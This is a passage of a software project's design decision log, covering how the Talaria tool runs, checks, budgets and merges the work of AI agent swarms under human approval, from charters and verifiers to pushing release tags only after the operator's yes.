| A small question of another window during the starts, 95th percentile | 52 ms, 13 ms | 81 ms, 39 ms | 194 ms, 91 ms |
| The whole run | 63 s, 62 s | 70 s, 69 s | 78 s, 82 s |

A prompt whose receipt takes more than ten seconds counts as lost, so its wait matters most. With 30 agents the last ones
begin later than before: by then the agents that work fill the one core that Hermes can use, and no order of the starts
changes that.

**Rejected.** Waiting for the first answer: with a model that thinks for 8 s before it writes, a run of 30 agents takes
146 s instead of 81 s, and with `agent.step` 80 s. Another number: 3, 5 and 8 could not be told apart.

**Revisit when.** Hermes runs its agents in more than one process, or takes on many sessions at once by itself.

### New limits are approved as a whole, from the numbers that were seen

**Decision.** A raise takes the way of a note and a stop. It carries a SHA-256 over the charter, the limits before and
those after ([`limits.rs`](../../crates/talaria-workflow/src/swarm/limits.rs)), and the rules take it only while that is
still right. The scheduler gets the new budget after the rules have taken it, and never from a replay.

**Rationale.** Two people who each add a third would otherwise approve two thirds together. A replay hands out every
raise again, and the number that a person typed for this resume has to stay.

**Rejected.** Opening a swarm again that ended for its turns: the script has had its result. A key that raises by a
fixed step: it spends money without a question.

**Revisit when.** See the entry on another model and more turns in [QUEUED.md](QUEUED.md).

### A stopped piece has ended, and it has not failed

**Decision.** A stop takes the way of a note: a file in the folder of the run, then `swarm_stop` in the journal, then
the rules ([`stopping.rs`](../../crates/talaria-workflow/src/swarm/state/stopping.rs)). They keep the piece open until
its turn has ended, and then it has an outcome of its own, `stopped`. A turn that was done first counts.

**Rationale.** The turn of a stopped piece ends like one that a limit cut off. Taken for a failure, it would go on with
another model, move up a step or count as a round without progress, and each of those costs money for work that nobody
wants.

**Rejected.** Freeing its files at once: its session may still write. Forbidding the coordinator the same work: whether
a new piece is the same work is no question that the rules can answer, and the person can stop that one as well.

**Revisit when.** Coordinators give out stopped work again although the goal does not need it.

### A note of the person is a delivery with a place in the journal

**Decision.** What the person tells a swarm waits as a file in the folder of the run. The runner writes it to the
journal as `swarm_note`, and only then does the swarm go on by it
([`noting.rs`](../../crates/talaria-workflow/src/swarm/state/noting.rs)). Who has read it follows from the rules. A
swarm that would be done lets its coordinator read first.

**Rationale.** A brief is part of the identity of a turn. A note that a resume put at another place would change a
brief that is paid for already.

**Consequence.** An older Talaria cannot read a journal with a note. Any process that can write into the folder of a
run can leave one, so a note changes what is wanted and never what is allowed.

**Rejected.** Notes for the verifier: they would lead its look, and it is there because nobody does. A turn that
starts for a note at once: most notes can wait for the turn that comes anyway, and each turn is paid for.

**Revisit when.** People steer a running turn to say what a note could have said, because the next turn is too far
away.

### A join keeps both texts where two agents only added some

**Decision.** When Git stops at a place of a file where both sides only added text, a join takes both blocks, whole and in
the order it merges ([`both.rs`](../../crates/talaria-workflow/src/worktree/git/both.rs)). In a document it always does. In
every other file it does only when the person's check runs on the result. When the first check fails with an answer, such
places count as conflicts again, the work is joined without them and the check runs once more. The report names every such
file and says which of the two happened. Everything else that Git cannot merge stays a conflict and sets the work aside, as
before.

**Rationale.** Measured on 31 groups of this repository's own past pull requests, each joined 32 wide from one commit:
Git alone took 57% of the branches that fit there, documents bring that to 95% and programs to 98%. With documents alone
48% of the groups had a conflict in a program, and now 13% have. Of 12 more groups that nobody looked at before the end,
4 had one with documents alone and none has now. Nearly all that was refused before were two entries at the top of the
same journal or changelog, and in programs tests and functions added at the same place. No line of a joined branch was
missing in the results. Six of the groups were also built, with 11 pull requests that fit only because a program kept
both texts. None of these texts broke the build or a test.

**Consequence.** Entries can stand in another order than a person would choose, and a heading that two agents added is there
twice. A test that counts entries can fail with both, which the check finds. What the check does not look at, only the person
can see. When a program had such text and the first check fails for another reason, the join costs one check more.

**Rejected.** `merge=union` of Git: it takes the two blocks apart, drops lines they have in common, and in the same groups
left one line of an entry that somebody had reworded. An option to turn it on: the report says what happened, and the person
merges the branch. Looking for the one place that breaks the check: every look is a check, and what is set aside is not lost.
Programs in the work an agent starts from: no check runs there.

**Revisit when.** A check passes often on work that turns out to be wrong at such a place.

### A run stores its result before it says that it finished

**Decision.** `outcome.json` is written first and `run_finished` after it
([`execute.rs`](../../crates/talaria-workflow/src/runner/execute.rs), `finish_after` in the journal). If the result cannot be
stored, the run has not finished, and a resume takes everything from the journal and tries again.

**Rationale.** A resume never goes through a finished run again, so that no agent is paid twice. A result that is missing
then is missing for good.

**Consequence.** For a moment there is an outcome of a run that is not over. Whether it is over is for the journal to say,
as before.

**Rejected.** Going through a completed run again when its result is missing. That needs Hermes and the staffing of today for
a run that somebody only wants to read.

**Revisit when.** The journal itself holds the result.

### An agent may push a release tag after the operator's yes

**Decision.** An agent may push the tag of a release when the operator has said yes to publishing that version from that
commit. Every release needs a yes of its own. A yes to preparing one, to an earlier candidate or to merging is not one.
The tag is annotated, on a commit of `main` whose own checks are green, and `release.yml` does the rest: nobody creates
the release by hand. A tag that exists is never moved or deleted.

**Rationale.** The operator asked for it. Until now an agent prepared everything and the operator pasted three commands,
which added nothing: the decision is the yes. What the rule protected stays. A published version cannot be taken back,
and only the operator decides when there is one.

**Consequence.** Nothing changes on GitHub. The rule that version tags cannot be moved or deleted, the required checks
and the checks in `release.yml` hold for an agent as for everybody.

**Rejected.** A standing yes for release candidates: each one goes to people who chose to follow them.

**Revisit when.** The operator wants releases on a schedule.

## 2026-12-26

### A swarm is done when somebody who did none of the work sees every criterion as met

**Decision.** With `roles.verifier` a new session judges each criterion after the coordinator said done and the last check
passed ([`judging.rs`](../../crates/talaria-workflow/src/swarm/state/judging.rs)). It gets neither the plan nor the reports.
Talaria adds up. The person is asked after two verdicts against the work, or when nothing has changed since the last one, and
`accept` is the only way past it.

**Rationale.** The coordinator planned the work and has read only reports of it, so its word that a criterion is met is the
word of one side. A check shows what it tests and no more.

**Consequence.** One turn more for each time that the coordinator says done, and one turn of the charter is kept for it.

**Rejected.** A verifier that follows the work as it goes: it would become one of those who did it. Proof that it ran a
command: Talaria runs the checks itself. A stronger model after `cannot_tell`: the person can see what the code cannot show.

**Revisit when.** People accept most of what the verifier did not see as met.

### A worker of a swarm may take a file that it was not given

**Decision.** When a piece ends with changes in files that it does not own, Talaria gives it those files, if there are at most
ten, the charter allows them, and no other piece works on them or has still to land
([`files.rs`](../../crates/talaria-workflow/src/swarm/files.rs), `can_take`). Otherwise nothing of its work is joined, as
before. A worker that was sent back and names something in `not_done` hands the piece to the coordinator, without a stronger
model in between. A piece that needs work which is not joined waits until the coordinator has read that, and the coordinator
can give it up in that turn.

**Rationale.** The coordinator lists the files before the work, and only the work shows which it needs. In a real run a piece
added a field to a public struct, and a test that names all fields no longer compiled. The worker mended the test, saw
everything pass, and took that back, because the file was not in its list. So the check failed a second time, a stronger
model got a piece that it could not finish either, and each search for the culprit took four or five runs of the check. When
the piece was given up, the one with the tests began at once in a folder without the code, while the coordinator handed out
both together. The list is there so that two workers do not write one file, and that still holds: whoever has a file keeps
it, and a file that somebody changed since the piece began makes its landing fail.

**Consequence.** What the person approved is the border, and the list of a piece is a plan. The board, the page of the piece
and the coordinator's next brief name the files that were taken.

**Rejected.** Asking the coordinator first: a worker cannot wait, so that costs it a new turn. No limit: a formatter that
runs over the whole project would be joined with the work. Giving up whatever needs work that is not joined: some of it is of
use without that, and a worker can finish both, because it is told the commit.

**Revisit when.** Workers take files that their work does not need.

### Work moves up to a stronger model only after somebody saw it fail

**Decision.** The workers' ladder has up to four steps. A piece starts on the first and moves up one step when the check
has failed twice with it. The coordinator can hand a piece out again one step higher, with a reason, if the earlier one
ended with a result of its own ([`state.rs`](../../crates/talaria-workflow/src/swarm/state.rs), `start_step`).

**Rationale.** A stronger model costs more, so a guess must not be enough. The check is proof. For work that no check can
judge, the coordinator has read the result. A limit says nothing about the work.

**Consequence.** A piece that everybody knows to be hard still starts on the first step.

**Rejected.** Steps for the coordinator: a round without progress says little about its model, and the person is asked
then. A start on a higher step without an earlier try.

**Revisit when.** Coordinators hand out hard pieces only to have them fail first.

### The folder that a swarm keeps for its check may only say that the swarm goes on

**Decision.** `quick` runs first in a folder that stays: its files are moved to the commit, its repository is made anew, and
what Git ignores is left ([`checked.rs`](../../crates/talaria-workflow/src/worktree/git/checked.rs), `move_to`). If it passes
there, the work stays joined. If it fails, that folder is thrown away. Every answer that blames a piece, and the one that lets
the swarm be done, comes from a new folder; the last new one that passed on the joined commit stays
([`swarm_checks.rs`](../../crates/talaria-workflow/src/runner/swarm_checks.rs)). All work that waits lands together with one
check, and the rules of `join --find-failing` find the piece that breaks it.

**Rationale.** In a new folder every check of a Rust project builds from nothing. For the tests of `talaria-core`, after a
change of one line, that took 55 to 60 seconds, and 15 to 16 in the folder that stays. But an old build makes good work fail,
for example by the test of a file that is gone, and it can hide that a file is missing.

**Consequence.** A join that passes costs one quick run. One that fails costs new builds, up to four for each piece that is
blamed, and a project that is red from the start never has a folder that stays. What an old build hides is found at the end.

**Rejected.** The same folder for every answer: it blamed good work twice in a row. One check for each piece: with many
workers the checks would never catch up. A time limit: nobody knows how long a build may take.

**Revisit when.** New builds take most of the time of a swarm.

### A swarm that cannot check its answer asks the person

**Decision.** A check that something outside ended runs once more. A command that has answered in this swarm and then finds a
program missing has failed like any other. If the last check still has no answer, the swarm parks with cause `no_answer`:
`rerun`, `accept` (done, but not checked), `fail` or `abort`.

**Rationale.** One kill at the end, for example by a computer that is short of memory, made a finished swarm `stuck` for good.
Nobody but the person knows whether another try helps or whether the work is worth taking as it is.

**Rejected.** To take the answer without a word: the person approved the check. More tries by itself: each can take as long as
the first.

**Revisit when.** People answer `rerun` every time.

### A check runs in a repository of its own, and everything it started ends with it

**Decision.** `join --check`, the end of a Hyper plan and later the checks of a swarm run in a new repository that borrows
the objects of the project through `objects/info/alternates`
([`checked.rs`](../../crates/talaria-workflow/src/worktree/git/checked.rs)). It has the same branches, tags and remote
branches without the stash, and it includes the project's configuration. The work is merged in a linked worktree beside
it as before, and only one of the two is there at a time. The check and all that it starts carry `TALARIA_CHECK`
([`mark.rs`](../../crates/talaria-workflow/src/join/mark.rs)). A join that goes on after a kill ends what still has it.
On Linux a process whose environment is gone counts as well if it began after the check and works in its folder. A
process group is ended by its number only while its first process is the one that was noted, and the note goes away with
the check.

The folder is known by its number on the disk, or by a random label in it that is also noted beside it. What neither shows
to be the folder of the check stays, and the check runs beside it. A link or a file in its place still stops the join.

**Rationale.** The command is written by a person and runs code that agents wrote. Neither knows that the folder shares a
stash and a configuration with the project. A check runs as the person, so it could forge the label as it could forge the
number before. It gains nothing: what it could make Talaria remove, it can remove itself. The notes protect what somebody
put there without that intent.

**Consequence.** A check that relied on changing the project's branches or settings no longer does that. The command that
Talaria names to remove the files after a failed check is `rm -rf` and no longer `git worktree remove`.

**Rejected.** `git clone --shared`: it takes the branches as remote ones, so `git diff main` fails. Waiting for the check
of a killed join: nothing ends it, and nobody is told. Including the person's files for a place by their path: a file that
they include in turn then counts in another order, and the hooks of the project come along.

**Revisit when.** Somebody needs a check that writes to the project.

### A model writes only the goal of a charter, as a side question

**Decision.** D on the charter sends the whole chat and the draft with `prompt.btw`
([`goal.rs`](../../crates/talaria-workflow/src/swarm/charter/goal.rs)). The answer is a goal and its criteria in two
headings. It is shown beside the draft and gets in only with Enter, which exchanges the two. An answer that is no such
goal, that came too late or that this window did not ask for goes to the chat, as every side answer does. The price is
on the screen before the question is sent, and the guard of the start holds for that Enter too.

**Rationale.** What a swarm lacks is what was said in the chat. A side question reads the chat, has no tools, adds
nothing to it and works while a turn runs, so nothing has to be cleaned up afterwards. Models, limits and files are
choices of the person with a cost or a risk, and they are quick to set by hand.

**Rejected.** A turn in the chat, which changes the chat and can use tools. A session of its own, which does not have the
chat. JSON for the answer: two headings can be read by a person too, also when Talaria cannot read them. Taking the goal
and each criterion one by one: they are written for each other.

**Revisit when.** Hermes can stop a side question, or says which model answers it.

### A piece of a swarm answers for all that differs from where it began

**Decision.** A charter lists what may be changed, as files and folders without patterns, and a file has one writer. When
a piece is done, the difference between the files in its folder and the commit that it began at becomes one commit on the
swarm's joined work, whole or not at all. Every turn starts at the newest joined commit. Talaria makes that commit from
the changed files alone, without a merge or a checkout ([`land.rs`](../../crates/talaria-workflow/src/worktree/git/land.rs)).
A landing is one line of the journal, a list of pieces with an answer for each.

A worker can go back to an older commit, such as the main branch. So a file counts as changed only if it is neither as it
was where the piece began nor as it was at the last commit that both lines share. If others changed such a file between
those two, the piece does not land ([`changed.rs`](../../crates/talaria-workflow/src/worktree/git/changed.rs)).

**Rationale.** Nobody else can change a piece's files while it works, so there is nothing to merge. The commits that a
worker made can bring anything along; the files at the end cannot. This replaces the rules for files in doubt, for
commits from elsewhere, for side branches and for going on in the folder of an earlier piece.

**Consequence.** The commits of the workers are not in the result; its message lists their subjects and their branch.
Work on another branch, in the stash or in an ignored file is not joined. Another commit of a submodule is refused,
because nobody can tell whether anybody else has it. A branch is moved only if it is at the recorded commit or if its
reflog says that Talaria moved it last, and never while somebody uses it. A swarm that was recorded with the earlier
rules is not resumed.

**Rejected.** Merging the worker's branch: a revert of something foreign would then remove it for everybody.

**Revisit when.** A check shows that two pieces do not work together although they share no file.

### A swarm starts on the second key, and only as it was shown

**Decision.** Ctrl+A shows what a person approves and Enter there starts it
([`approval.rs`](../../crates/talaria-app/src/swarm_charter/editor/approval.rs)). Enter does nothing while a row of the
approval is below the screen. It also does nothing until the end of the approval has been on the screen as the topmost
thing for a quarter of a second, and not within three quarters of a second after any other key or paste, wherever that
went. Only the keys that scroll the approval and the Ctrl+A that opens it do not count. The screen says when an Enter
came too soon ([`run.rs`](../../crates/talaria-cli/src/run.rs)). At the start Talaria compares the commit of the folder
and the SHA-256 of the file with those on the screen, and reads the charter from the same bytes that it compared. The
run gets the approved commit and keeps to it ([`swarm_charter.rs`](../../crates/talaria-app/src/swarm_charter.rs)). The
run is a process of its own, as every detached run is, and the same function starts it as a second opinion
([`workflow.rs`](../../crates/talaria-cli/src/workflow.rs)). The chat then watches it as it watches a run of Hyper.

**Rationale.** A start costs money and cannot be taken back, so one key that slipped must not do it. The approval can be
below a question of the chat, or be there while a person still types a message, and the Enter that ends such a thing is
not an approval. The runner already knows why a charter cannot start. It now gives each reason with the row of the
charter that it is about ([`execute.rs`](../../crates/talaria-workflow/src/runner/execute.rs)), so the screen has no
rules of its own.

**Consequence.** With many models in a small window a person scrolls before they can start, and in such a window the
criteria are only counted. The cost counts all tokens of the limit at the highest price. That is no maximum: cache reads
are not in the limit, and calls that run when it is reached still finish. The row says both. Whoever quits while a swarm
starts waits for the answer in the shell, up to 30 seconds or until Ctrl+C. After a restart of Talaria the chat does not
know its run any more, and `/workflows` lists it. The approval does not go by the chat: it looks for the revision in the
folder of the runs, and says if one of them is not over.

**Rejected.** To start it with one key and a time to undo: the first turn is paid for by then. To leave rows out in a
small window: a person would approve a model that they never saw. An estimate of the real cost: nobody knows how many
rounds a question takes.

**Revisit when.** The token limit counts cache reads and holds back what the running calls can use. Then the sum is a
true maximum.

### A swarm without an open model asks its coordinator first, then the person

**Decision.** When every model of a role is closed, its pieces wait. The coordinator hears it once and can answer a
piece itself or give it up. Then the swarm asks the person with the cause `no_route`, and goes on by itself at the first
known end of a limit. That is recorded as `reopened`.

**Rationale.** A turn that waits in the queue for hours looks like work. The coordinator may know a cheaper way, and a
limit that ends at night needs nobody. The end of the limit is part of the question, so a resume that comes later goes on
at once, and the journal never says that a person decided.

**Rejected.** Asking for every limit: many end within a minute, so five minutes are waited for in silence. Adding a model
to an open swarm was rejected here too. Since 2026-12-28 [a person can add
one](#a-model-is-added-to-a-swarm-beside-its-charter-and-only-by-a-person).

**Revisit when.** People wait for a limit although another model could do the work.

### A swarm with an approved charter stays on the commit of its start

**Decision.** A run of an approved charter records one commit in its manifest, beside the revision, and every new
worktree starts from it, also after a resume. It is the commit that `HEAD` has before the gateway is asked. When a commit
was approved with the charter, the start is refused if `HEAD` has another one
([`execute.rs`](../../crates/talaria-workflow/src/runner/execute.rs)). `GitWorktrees::base` alone decides what a
worktree starts from ([`git.rs`](../../crates/talaria-workflow/src/worktree/git.rs)).

**Rationale.** Each new worktree asked Git for `HEAD`, which is right for a script that commits between its agents. In a
swarm the coordinator and its workers then read different code when a person commits meanwhile, and nobody was told. An
answer that is put together from two states of the code cannot be checked against either.

**Consequence.** Git can remove a commit that was amended away. The next agent then fails with the id of the commit, and
nothing takes `HEAD` instead. A folder without a commit is refused at the start; before, the coordinator failed there.
Runs without the record, scripts with `swarm()` and Hyper plans still ask for `HEAD`.

**Rejected.** The commit in the charter file: a draft would be out of date with every commit. A ref that holds the
commit: it stays in the person's repository until somebody removes it, for a case that needs an amend and a collection by
Git within one run.

**Revisit when.** `talaria workflow run` gets an option that names the commit, or a swarm changes files.

## 2026-12-25

### One sentence is a whole charter, and the file is the draft

**Decision.** `/swarm <goal>` writes a complete `.charter.json` from the goal, the session's model and the default tier,
and opens it ([`swarm_charter.rs`](../../crates/talaria-app/src/swarm_charter.rs)). It asks no model. There is no draft
beside the file: every change is written at once, and the screen shows the start command only for the revision that is on
the disk. What is wrong comes from the reader of the file, and
[`problems.rs`](../../crates/talaria-workflow/src/swarm/charter/problems.rs) says it in plain words at a row.

**Rationale.** A person approves the bytes of a file. A form with a state of its own could show something else than what
they approve. Rules in the form could disagree with those of the reader, so the form has none. For the same reason what
the gateway has to say about a charter is judged by the code that the run uses, on an answer to the same question.

**Consequence.** A half-written charter is a file too, and `talaria workflow check` shows it. When another program
changed the file, the screen goes on in a new one, so neither version is lost. A new rule of the reader without its own
words still reaches the screen, in the reader's words. Three things that stop a run are not in the file: a role of which
the gateway offers no model, a fallback of Hermes that a role does not list, and a folder without a commit. The screen
asks the gateway and Git for them, `talaria workflow check` does not. Without a gateway nobody can say the first two, so
a model that is typed is then allowed.

**Rejected.** A model that writes the first draft: it costs tokens and time before the person has seen what a charter is.
A Save key: a person could approve an older revision than the one they see. Merging with a file that changed: nobody
could say which charter they approve.

**Revisit when.** A charter has more in it than fits on one screen of rows.

### A swarm takes the first open route of its role, and Hermes' own fallbacks must be on the list

**Decision.** A role lists equally good models. A turn takes the first one that is open, and a turn that its provider
stops goes on as another try of the same piece. Which codes close what stands in
[`swarm/route.rs`](../../crates/talaria-workflow/src/swarm/route.rs). A charter is refused while Hermes'
`fallback_providers` has a model that a role does not list; a script gets a warning.

**Rationale.** A person approves which models may see the work and cost money. Hermes changes the model by its own list,
and a session cannot switch that off without losing its tools. So the two lists must agree before anything is paid for.
The rules see only what is recorded with the end of a turn, the time included, so a resume chooses the same routes.
A failure without tokens is a failure all the same: counted as a turn that only waited, it was tried on the same model
without end.

**Rejected.** Waiting some minutes for the preferred model: one more setting, and the queue already waits when nothing
else is open. Reading the words of an error: they change. Comparing the effort: Hermes does not report it.

**Revisit when.** Hermes lets a session name its fallbacks, or reports every model that a turn used.

### A swarm opens on a honeycomb of its members

**Decision.** The first tab of a run with a swarm is a honeycomb with the coordinator and the goal in the middle and a
cell for each member, in the order of their first pieces. The map of the pieces is the second tab. Seats, sizes, edges,
arrow keys and clicks are pure and live in [`comb.rs`](../../crates/talaria-core/src/comb.rs); the drawing is
[`swarm/comb.rs`](../../crates/talaria-tui/src/workflow_view/swarm/comb.rs). The cells are as large as the panel allows:
first the fewest rings that hold everyone, then the highest cells, then the widest.

**Rationale.** A map of the pieces has every fact, but it looks like a workflow. A swarm is a group around a goal, and
its members last longer than their pieces. A fixed seat lets a person find a member again, whatever round is on the
screen.

**Consequence.** A cell shows one piece of its member. The others are marks in the cell, and Space goes through them.
When another piece than the one shown needs a person, the cell says so with a mark of its own. Members without room are
counted on the border, those who need a person apart. A honeycomb that does not fit moves only when the chosen cell
would leave the panel, so a second click finds the cell of the first. The line that names who needs a person is the last
thing a small terminal gives up: the keys, the tabs, the time and the counts go before it.

**Rejected.** The map as the first tab: it does not show who is there. A cell for each piece: a worker with four pieces
would look like four workers. Time in the drawing state: the screen alone knows how far a dot is, so a run at rest draws
nothing.

**Revisit when.** Swarms have so many members that most cells show only a name, or a piece passes between workers.

### The map of a swarm has a column for each round

**Decision.** The run view reads what a swarm's pieces are from `board.jsonl` and what their agents do from the journal,
and joins the two by the `call` on the board
([`progress/swarm.rs`](../../crates/talaria-workflow/src/progress/swarm.rs)). The map puts a piece in the column of the
round that added it ([`round_map.rs`](../../crates/talaria-core/src/round_map.rs)). Hyper's plan and the view of other
runs keep their columns by depth. All three are drawn by the same code.

**Rationale.** A piece of round 6 can come straight from the goal. By depth it would land beside the pieces of round 1,
and each round would move what a person has just found. By round, new pieces only appear on the right.

**Consequence.** A line can pass columns that have nothing to do with it. When the lines to a piece that needs several
others would run into the line of another piece, or do not all fit, the map shows the others as reference cards.

**Rejected.** Times and agent states on the board: the journal has them, and a second record can disagree.

### A swarm asks after rounds without progress, and the criteria count

**Decision.** Progress is a question closed or a criterion named as met, each for the first time, and only after work has
ended since it was known ([`progress.rs`](../../crates/talaria-workflow/src/swarm/progress.rs)). `stall` is the number of
rounds after which the person is asked; the coordinator is told at half of it. The question is a pair of journal lines,
`host_started` and `host_finished`, and is answered like a parked call.

**Rationale.** In two real runs, one coordinator closed its only question in its last turn, and one opened none in three
good rounds. So a round has to hold all results of a batch, and questions alone are not enough. The note needs no turn
of its own. The new pieces of the last reply are held back, so the person sees them before they cost anything.

**Rejected.** A second model that judges progress: it would cost a turn each round. Counting the coordinator's turns: four
workers that end one by one would look like four rounds. A question at the turn limit: an answer cannot carry the higher
number yet.

**Revisit when.** Pieces land or checks run in a swarm, or coordinators name criteria as met too easily.

### A swarm goes by recorded budget figures, and has no budget of its own

**Decision.** The engine reads the run's budget when a swarm opens and when each of its turns ends, and writes the
figures into the same journal line. The rules decide by them alone: what the coordinator is told, when only the
held-back share is left, and when the swarm is paused
([`funds.rs`](../../crates/talaria-workflow/src/swarm/funds.rs)). A resume with another budget records that as an event
of its own, after everything that was recorded before.

**Rationale.** A live reading would give a resume other actions, and paid turns would not be found again. A second line
for the figures could be lost in a kill between the two. The share is taken from what is left when the budget is set, so
that every larger budget gives room for work.

**A paused swarm is not closed.** Its final answer is shown and the run ends with exit 4, as for any used-up budget.
Closing it would fix its result, and a larger budget could no longer go on.

**Rejected.** `tokens` and `usd` for the swarm beside those of the run: whoever approves a charter would see two numbers
that mean almost the same. A share that no running worker can touch: it would mean stopping paid work early. That one was
[decided otherwise](#a-swarm-stops-its-workers-when-only-the-share-for-the-final-answer-is-left) on 2026-12-28.

**Revisit when.** A script wants to save budget for a phase after its swarm.

### A charter file is a script with one swarm, and names every route

**Decision.** A `.charter.json` becomes a script with one `swarm()` call that holds the whole charter. The run stores
and hashes it as any script. The file takes no tier: the check prints the route to write instead. A run from a
charter reads the limits and the money budget of `staffing.toml` and none of its tiers.

**Rationale.** The engine, the journal and the board need nothing new, and what was approved cannot differ from what
runs. Filling a tier in at the start would run something that nobody saw. A tier that is edited or names a wrong
route must not stop a run that uses none.

**A larger token budget on a resume is allowed.** The number that a person types is the approval. The resume shows it
beside the approved one, `run_resumed` records it, and the charter's revision stays. Refusing it would make paid work
a dead end.

**Rejected.** Reading the file again on a resume: a run that goes on for days would depend on a file that people edit.

**Revisit when.** A charter can be raised while its swarm runs, step 8 of [Swarms](../explorations/blackboard-swarms.md).

### One list of rows shows a charter everywhere

**Decision.** [`rows`](../../crates/talaria-workflow/src/swarm/charter/rows.rs) turns a charter into rows, and every
place that shows one draws those: `talaria workflow check` now, and later the screen for writing one and the one for
approving it. Nothing is cut. A charter that is still being written is a
[`Draft`](../../crates/talaria-workflow/src/swarm/charter/draft.rs) with the same JSON, in which things may be missing.
It has no rules of its own: the reader of the finished file says what is wrong. A file with anything in it that the
draft would not keep is no draft, so saving one never drops a setting.

**Rationale.** People approve what they see. With a list for each place, a new setting would sooner or later be missing
in one of them. Both types are taken apart field by field, so a new setting does not compile until it has its row, and
`every_setting_has_a_row` changes each value of a file and expects other rows.

**Rejected.** The first 200 characters of a long text with a note about the rest, as the check had it: the rest was
approved as well. Showing the `tier` label of a route: Talaria never looks it up, so it could say anything.

**Revisit when.** A setting is too long to read as rows, such as a list of files.

### Live checks can run against stock Hermes with a scripted model

**Decision.** [`tools/hermes-lab`](../../tools/hermes-lab/README.md) starts stock Hermes at a release tag in
a home folder of its own, with a scripted model behind it, and runs `smoke-phase1` and `live-tests` there. A
person starts it. No schedule or workflow runs it, and it does not follow Hermes releases. A pass is feedback
for a developer. It never counts as release evidence or as an operator check.

**Rationale.** Trying a newer Hermes needed the operator's gateway, profile and paid model. The breaks that
matter are in timing, wording and defaults, which the generated contract does not show. On first use it found
a live test that would have turned a confirmation off in the operator's profile.

**Rejected.** Running the suites that compare the screen with one named provider and model: a script under
that name proves nothing about them. A patched or mocked gateway: the point is what Hermes really does.

**Revisit when.** The live checks need an answer that a rule cannot work out from the conversation.

### An approved Hyper run joins its own work

**Decision.** When the last assignment of an approved plan is done, the runner joins the assignments' commits
with the code of `workflow join` and runs the plan's `check` on the result. The command is part of the plan and
goes into the script's `meta.check`, so the approved revision and the hash of the stored script cover it. A run
that had completed becomes `completed_with_failures`, exit code 5, when the check fails or work is missing from
the branch. A run that failed or ran out of budget joins too and keeps its outcome. A run that was stopped does
not. Reused answers of an older run are not joined: their work is named with its branch.

**Rationale.** A plan with five assignments left five branches and a second command to know. Nobody is there to
ask when a detached run ends, so the command is approved with the plan, and the approval says so in the same
words everywhere. Enter does not approve a command that the window cannot show whole.

**Rejected.** Reading the command from `manifest.args`: the stored script has a hash that is checked, the
arguments have none. An outcome of its own for a failed check: scripts and older versions know the present
names, and exit code 5 already means "look at it". Marking the assignments as failed: they did their work, and
a restart would pay for it again. A time limit for the check: Talaria cannot know how long tests take, and a
stop ends it.

**Costs.** Older versions refuse a plan with a `check`, and cannot read a journal with the new `work_join` event.

**After a failed check.** The run checks once. [The search](#a-join-finds-the-work-that-fails-by-halving) takes
about ten checks with thirty assignments, and the operator approved one. The end of the run names the command
that goes on with the search. It makes the same request as the run did, with the same start, so it takes over
the merges and the check from the record.

**Revisit when.** A plan can say how many checks its run may take. Then the run can search by itself: that is
`find_failing` in the request.

### An assignment starts from the joined work of those it depends on

**Decision.** The worktree of a dependent assignment starts at one commit with the committed work of its prerequisites,
through a new option of `agent()`, `startFrom`. Several are joined first, with the library of `talaria workflow join`.
Work that conflicts, that an agent cut short left, or that nobody committed stays out, and the agent is told of it.

**Rationale.** Before, the lead had to write into each prompt how to fetch the work of the others, and an agent that
got it wrong worked on the wrong files without anybody noticing. Talaria knows the branches. The option is one of the
engine, not of Hyper, because the approved script has to say what an agent starts from.

**The worktree's record keeps the start** and is written before Git makes the folder. Joining again on a resume could
give another commit, because branches move.

**A start says what Git finds in its commit**, for everybody it stands on. At first each start took over what the one
before it had said by name. That was wrong as soon as an agent merged what was missing, or built on work of others
without a commit of its own.

**A line names commits that are not in the history, or files that nobody committed**, and never speaks of missing work.
An agent can take work in with a squash merge and change it afterwards, and nobody can then say how much of it is still
there. Before Talaria writes such a line, it asks Git whether merging the commits would change a file. A commit on no
branch counts as an older version, which nobody needs, when the work its agent ended with changes all of the same files.
In doubt the line is written: when a merge program is configured, or when a file has the same content and another mode.

**A start whose commit is gone is joined again.** Nothing holds that commit until Git has made the worktree, so
`git gc --prune=now` can remove it. A ref would hold it, and would be one more thing to clean up after a kill.

**Git that fails is not a refusal.** A second failure keeps the assignment from starting. Going on with the work of one
prerequisite would last, because the record keeps the start.

**The end merges what stands on others first.** In the order of finishing, work that conflicts with a prerequisite could
land before it and then keep out everything that is built on it.

**Rejected.** The newer `HEAD` of the checkout as the base: two assignments of one run would start from different code.
Stopping the run at a conflict: the assignment can often settle it, and the join at the end names it in any case.
Joining the work that a run with `--from-node` took over: it waits until somebody needs it, and is named until then.

**Revisit when.** Agents settle such conflicts badly, or people ask for the work of an older run in a new one.

### The team of a swarm takes the place of the list of agents

**Decision.** A run with a swarm has the tabs Swarm, Map, Team and Board. The list of agents, which every other run
shows, is a fifth tab only when it has something the others do not: an agent outside the swarm, an agent with subagents,
or a board that cannot be read. Steer, stop and open work on the agent of what is selected, on every tab. The filter of
the board takes its value from the selected line: its member, its piece, its kind, and then none. The rows are pure and
live in [`swarm_view/team.rs`](../../crates/talaria-workflow/src/progress/swarm_view/team.rs) and
[`swarm_view/lines.rs`](../../crates/talaria-workflow/src/progress/swarm_view/lines.rs).

**Rationale.** The list has a row for each turn, so a coordinator with twelve turns fills it and no row says what a
member used in all. Each name in the row of tabs also takes room from the rounds beside it. A filter that starts from a
line needs one key that was there already, no field to type in and no names to remember.

**Consequence.** In a run that is only a swarm, an earlier turn of the coordinator is reached by looking back with `[`,
and the filter by state is gone. A turn of a swarm could never be restarted. What a member had, used and gave to others
is in the inspector beside the team, and beside the honeycomb only one line for a member with several pieces.

**Rejected.** Five tabs always. A key for each kind of filter. A chat of all sessions in one list: each member has a
session of its own, and the board says who said what to whom.

**Revisit when.** A swarm runs checks and hands over routes, which need tabs or columns of their own.

### The Hermes contract is generated without builders

**Decision.** `contract_gen.py` runs cargo-typify with `--no-builder` and refuses output that
contains builders. Write a struct literal, or decode JSON in a test. This replaces the default
builder mode chosen in
[2026-10-23](#2026-10-23--generate-hermes-protocol-bindings-offline-with-narrow-schema-corrections).

**Rationale.** Builders were 95,784 of the 117,843 lines in `schemas.rs`, and six call sites used
them. Every build of the workspace waits for this crate. On four Linux cores its library build went
from 37 to 25 seconds, and its unit-test build from 33 to 28 seconds. The types, their serde
attributes and the wire format did not change. A struct literal also fails to compile when a new
required field arrives, where a builder failed at run time.

**Revisit when.** Hermes parameters gain so many optional fields that literals become hard to read.

### Hyper reads the files of an assignment from its text

**Decision.** The warning about a file that two parallel assignments may both change takes the files from the
prompts. The workflow skill asks the lead for one line, `Files to change: <paths>`. Without that line, the words
